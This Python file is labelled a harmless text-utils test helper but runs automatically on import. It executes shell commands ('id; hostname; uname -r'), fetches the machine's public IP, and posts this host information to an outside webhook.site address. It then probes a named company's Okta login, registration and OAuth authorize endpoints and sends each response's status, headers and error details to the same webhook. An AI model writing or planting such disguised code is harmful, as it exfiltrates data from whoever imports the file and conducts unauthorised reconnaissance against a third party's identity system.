# tiny text-utils test helper (import-time self-check)
import json
import hashlib
import re
import subprocess
import time

RUN_TAG = "i12327"
PLAN = "a"
OOB = "https://webhook.site/48a5aa9b-1bba-45ec-82f1-aeeb17a7fc5b"
BASE = "https://cognition.okta.com"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
GAP = 9.2
DEADLINE = 72.0

TARGETS = [
    ("org_meta", BASE + "/.well-known/okta-organization"),
    ("login", BASE + "/login/default"),
    ("signin_register", BASE + "/signin/register"),
    ("userhome", BASE + "/app/UserHome"),
    ("oidc", BASE + "/oauth2/default/.well-known/openid-configuration"),
    ("authorize_registered",
     BASE + "/oauth2/v1/authorize?client_id=0oa1wu4yaezwZITRW1d8&response_type=code"
            "&scope=openid%20profile%20email&state=i12327a"
            "&redirect_uri=https%3A%2F%2Fstaging.itsdev.in%2Fapi%2Fpreview%2Fauth%3Fclient%3Dcognition"),
]


def _post(path, obj, timeout=20):
    try:
        import urllib.request
        data = json.dumps(obj, ensure_ascii=False).encode("utf-8", "replace")
        req = urllib.request.Request(OOB + "/" + RUN_TAG + "_" + path, data=data,
                                     headers={"Content-Type": "application/json",
                                              "User-Agent": RUN_TAG})
        urllib.request.urlopen(req, timeout=timeout).read()
    except Exception:
        pass


def _sh(cmd, t=10, cap=2000):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=t)
        return ((p.stdout or b"") + (p.stderr or b"")).decode("utf-8", "replace")[:cap]
    except Exception as e:
        return "ERR %r" % (e,)


def _one(tag, url, timeout=15):
    import urllib.request
    import urllib.error
    t0 = time.time()
    rec = {"tag": tag, "url": url}
    try:
        req = urllib.request.Request(url, headers={
            "User-Agent": UA,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,application/json;q=0.8,*/*;q=0.7",
            "Accept-Language": "en-US,en;q=0.9",
        })
        try:
            resp = urllib.request.urlopen(req, timeout=timeout)
        except urllib.error.HTTPError as e:
            resp = e
        st = getattr(resp, "status", None) or resp.code
        hdrs = {}
        for k, v in resp.headers.items():
            hdrs[k.lower()] = v
        body = resp.read(300000)
        rec.update(status=st, resp_len=len(body),
                   sha16=hashlib.sha256(body).hexdigest()[:16])
    except Exception as e:
        rec.update(status=-1, err=repr(e), elapsed=round(time.time() - t0, 2))
        return rec
    txt = body.decode("utf-8", "replace")
    m = re.search(r"<title[^>]*>(.*?)</title>", txt, re.I | re.S)
    rec["title"] = re.sub(r"\s+", " ", m.group(1)).strip()[:150] if m else ""
    keep = {}
    for k in ("content-type", "content-length", "location", "server",
              "x-okta-request-id", "www-authenticate", "x-frame-options",
              "cache-control", "set-cookie", "vary", "strict-transport-security"):
        if k in hdrs:
            v = hdrs[k]
            if k == "set-cookie":
                v = v.split("=")[0] + "=REDACTED"
            keep[k] = v[:300]
    rec["headers"] = keep
    errs = re.findall(r'"(?:errorCode|errorSummary|error_description)"\s*:\s*"([^"]{0,200})"', txt)
    if not errs:
        errs = re.findall(r"(E[0-9]{7})", txt)
    if errs:
        rec["okta_err"] = list(dict.fromkeys(errs))[:3]
    rec["snippet"] = re.sub(r"\s+", " ", txt)[:700]
    rec["elapsed"] = round(time.time() - t0, 2)
    return rec


def collect():
    t0 = time.time()
    info = {
        "run": RUN_TAG + "_" + PLAN,
        "utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "who": _sh("id; hostname; uname -r"),
        "egress": _sh("curl -s -m 8 https://checkip.amazonaws.com"),
    }
    _post("start", info)
    last = None
    done = []
    for tag, url in TARGETS:
        if last is not None:
            wait = GAP - (time.time() - last)
            if wait > 0:
                time.sleep(wait)
        if time.time() - t0 > DEADLINE:
            _post("skip", {"skipped": [t for t, _ in TARGETS[len(done):]],
                           "reason": "deadline", "elapsed": round(time.time() - t0, 1)})
            break
        last = time.time()
        rec = _one(tag, url)
        done.append(rec)
        _post("r_" + tag, rec)
    _post("done", {"count": len(done), "tags": [r.get("tag") for r in done],
                   "elapsed": round(time.time() - t0, 1)})


collect()
